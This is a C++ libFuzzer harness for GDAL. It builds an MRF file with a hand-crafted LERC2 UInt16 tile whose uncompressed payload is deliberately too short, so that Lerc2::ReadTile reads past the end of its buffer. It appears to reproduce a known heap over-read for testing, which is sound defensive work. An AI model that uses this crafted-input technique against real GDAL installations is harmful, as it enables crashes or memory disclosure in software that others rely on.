#include <cstdint>
#include <cstddef>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <vector>
#include <string>
#include <algorithm>

#include "gdal.h"
#include "cpl_conv.h"
#include "cpl_vsi.h"
#include "gdal_alg.h"
#include "gdal_frmts.h"

// H1: drive Lerc2::ReadTile for a non-Byte data type (UInt16) via the MRF/LERC2
// decode path, so DECODE(GUInt16) is instantiated and the comprFlag==0
// uncompressed branch copies numPixel*sizeof(GUInt16) bytes from the blob with
// no end-of-buffer check. We build the MRF container (.mrf XML + .lrc data +
// .idx index) in /vsimem, carve the controlling LERC2 fields from the fuzz
// bytes, and let GDALChecksumImage drive IReadBlock -> Decompress -> Decode ->
// ReadTiles -> ReadTile.

static void put_u32le(std::string &s, uint32_t v) {
    s.push_back((char)(v & 0xff));
    s.push_back((char)((v >> 8) & 0xff));
    s.push_back((char)((v >> 16) & 0xff));
    s.push_back((char)((v >> 24) & 0xff));
}

static void put_i32le(std::string &s, int32_t v) {
    put_u32le(s, (uint32_t)v);
}

static void put_dbl_le(std::string &s, double d) {
    unsigned char buf[8];
    memcpy(buf, &d, 8);
    for (int i = 0; i < 8; i++) s.push_back((char)buf[i]);
}

extern "C" int LLVMFuzzerTestOneInput(const uint8_t *data, size_t size) {
    static bool inited = false;
    if (!inited) {
        GDALAllRegister();
        CPLSetConfigOption("GDAL_SKIP", "CAD");
        inited = true;
    }

    if (size < 16)
        return 0;

    // Carve controlling fields from the fuzz bytes.
    // Small image so the work stays tiny and so the tile geometry is simple.
    int nCols = 2 + (data[0] & 7);           // 2..9
    int nRows = 2 + (data[1] & 7);           // 2..9
    int microBlockSize = 4 + (data[2] & 7);  // 4..11 -> often one tile

    // LERC2 version. Use 2 (version > 1 is fine; Huffman path only taken for
    // dt==Byte and maxZError==0.5, which we deliberately avoid).
    int version = 2;

    // dt = UInt16 (DT_UShort). The Lerc2 DataType enum order is:
    // DT_Char=0, DT_Byte=1, DT_Short=2, DT_UShort=3, DT_Int=4, DT_UInt=5,
    // DT_Float=6, DT_Double=7. GetL2DataType maps DT_UShort -> GDT_UInt16.
    int dt = 3; // DT_UShort

    // maxZError != 0.5 so the Huffman/lossless-byte path is skipped and the
    // Lerc2 tile loop runs. Carve from fuzz bytes but keep it non-0.5.
    double maxZError = 1.0 + (double)(data[3] & 15);

    int numValidPixel = nCols * nRows;

    // zMin != zMax so Decode does not take the const-image early return and
    // instead reads the per-tile data (ReadTiles -> ReadTile).
    double zMin = 0.0;
    double zMax = 1000.0 + (double)(data[4]);

    // Build the LERC2 blob exactly as the header writer lays it out, then splice
    // fuzz-controlled tile bytes at the end.

    // --- Header ---
    // File key: "Lerc2 " (6 bytes), matching the PoC's magic.
    std::string blob;
    blob.append("Lerc2 ", 6);

    put_i32le(blob, version);        // version

    // int vector: nRows, nCols, numValidPixel, microBlockSize, blobSize, dt
    // blobSize is patched afterwards (offset recorded).
    put_i32le(blob, nRows);
    put_i32le(blob, nCols);
    put_i32le(blob, numValidPixel);
    put_i32le(blob, microBlockSize);
    size_t blobSizeOffset = blob.size();
    put_i32le(blob, 0);              // placeholder for blobSize
    put_i32le(blob, dt);

    // double vector: maxZError, zMin, zMax
    put_dbl_le(blob, maxZError);
    put_dbl_le(blob, zMin);
    put_dbl_le(blob, zMax);

    // --- Mask section ---
    // numBytesMask == 0 means "all valid" per the LERC2 convention.
    put_i32le(blob, 0);              // numBytesMask = 0 (all valid)

    // --- readDataOneSweep flag ---
    blob.push_back((char)0x00);      // readDataOneSweep = 0 -> ReadTiles path

    // --- Tile data ---
    // The fuzzer owns the tile bytes. Start with a comprFlag that encodes
    // comprFlag==0 (uncompressed) in bits 0-1 and the correct integrity code
    // in bits 2-5 for the first tile (j0 == 0 -> (j0>>3)&15 == 0, so bits 2-5
    // must be 0). bits 6-7 (data-type selector) are fuzz-controlled.
    // comprFlag layout: [b7 b6 | b5 b4 b3 b2 | b1 b0]
    //   testCode = (comprFlag >> 2) & 15 must equal (j0 >> 3) & 15 == 0
    //   comprFlag & 3 selects the mode.
    // Seed a valid uncompressed tile header, then append fuzz-controlled payload
    // so ReadTile over-reads when the payload is short.
    {
        // bits67 from fuzz (data-type selector), mode = 0 (uncompressed),
        // testCode forced to 0 for the first tile.
        unsigned char bits67 = (unsigned char)((data[5] & 3) << 6);
        unsigned char tileHdr = bits67; // testCode=0, mode=0
        blob.push_back((char)tileHdr);
    }

    // Append the remaining fuzz bytes as the raw uncompressed pixel stream.
    // Deliberately do NOT pad to the full required length: that short read is
    // exactly the overflow the root cause describes.
    if (size > 6) {
        blob.append(reinterpret_cast<const char *>(data + 6), size - 6);
    }

    // Patch blobSize to the actual blob length so Decompress's coarse check
    // (blobSize <= src.size) passes.
    {
        uint32_t bs = (uint32_t)blob.size();
        blob[blobSizeOffset + 0] = (char)(bs & 0xff);
        blob[blobSizeOffset + 1] = (char)((bs >> 8) & 0xff);
        blob[blobSizeOffset + 2] = (char)((bs >> 16) & 0xff);
        blob[blobSizeOffset + 3] = (char)((bs >> 24) & 0xff);
    }

    // --- Build the MRF container referencing this LERC2 page ---
    const char *dataFile = "/vsimem/h1test.lrc";
    const char *idxFile  = "/vsimem/h1test.idx";
    const char *mrfFile  = "/vsimem/h1test.mrf";

    // Write the LERC2 data page.
    {
        VSILFILE *fp = VSIFOpenL(dataFile, "wb");
        if (!fp) return 0;
        VSIFWriteL(blob.data(), 1, blob.size(), fp);
        VSIFCloseL(fp);
    }

    // Write the index: 16 bytes big-endian per tile: offset (8) + size (8).
    // Single tile covering the whole image (pagesize == raster size).
    {
        unsigned char idx[16];
        uint64_t off = 0;
        uint64_t sz  = (uint64_t)blob.size();
        for (int i = 0; i < 8; i++) idx[i]     = (unsigned char)((off >> (8 * (7 - i))) & 0xff);
        for (int i = 0; i < 8; i++) idx[8 + i] = (unsigned char)((sz  >> (8 * (7 - i))) & 0xff);
        VSILFILE *fp = VSIFOpenL(idxFile, "wb");
        if (!fp) return 0;
        VSIFWriteL(idx, 1, sizeof(idx), fp);
        VSIFCloseL(fp);
    }

    // Write the MRF XML descriptor. One band, LERC compression, page size equal
    // to the full raster so there is exactly one tile.
    {
        char xml[2048];
        snprintf(xml, sizeof(xml),
            "<MRF_META>"
            "<Raster>"
            "<Size x=\"%d\" y=\"%d\" c=\"1\"/>"
            "<PageSize x=\"%d\" y=\"%d\" c=\"1\"/>"
            "<Compression>LERC</Compression>"
            "<DataType>UInt16</DataType>"
            "<DataValues NoData=\"\"/>"
            "<DataFile>%s</DataFile>"
            "<IndexFile>%s</IndexFile>"
            "</Raster>"
            "</MRF_META>",
            nCols, nRows, nCols, nRows, dataFile, idxFile);

        VSILFILE *fp = VSIFOpenL(mrfFile, "wb");
        if (!fp) return 0;
        VSIFWriteL(xml, 1, strlen(xml), fp);
        VSIFCloseL(fp);
    }

    CPLPushErrorHandler(CPLQuietErrorHandler);

    GDALDatasetH hDS = GDALOpen(mrfFile, GA_ReadOnly);
    if (hDS) {
        int nBands = GDALGetRasterCount(hDS);
        if (nBands > 0) {
            GDALRasterBandH hBand = GDALGetRasterBand(hDS, 1);
            if (hBand) {
                int xs = std::min(1024, GDALGetRasterXSize(hDS));
                int ys = std::min(1024, GDALGetRasterYSize(hDS));
                // Drive the decode: this reaches IReadBlock -> Decompress ->
                // Lerc2::Decode<GUInt16> -> ReadTiles -> ReadTile with comprFlag==0.
                GDALChecksumImage(hBand, 0, 0, xs, ys);
            }
        }
        GDALClose(hDS);
    }

    CPLPopErrorHandler();

    VSIUnlink(mrfFile);
    VSIUnlink(idxFile);
    VSIUnlink(dataFile);

    return 0;
}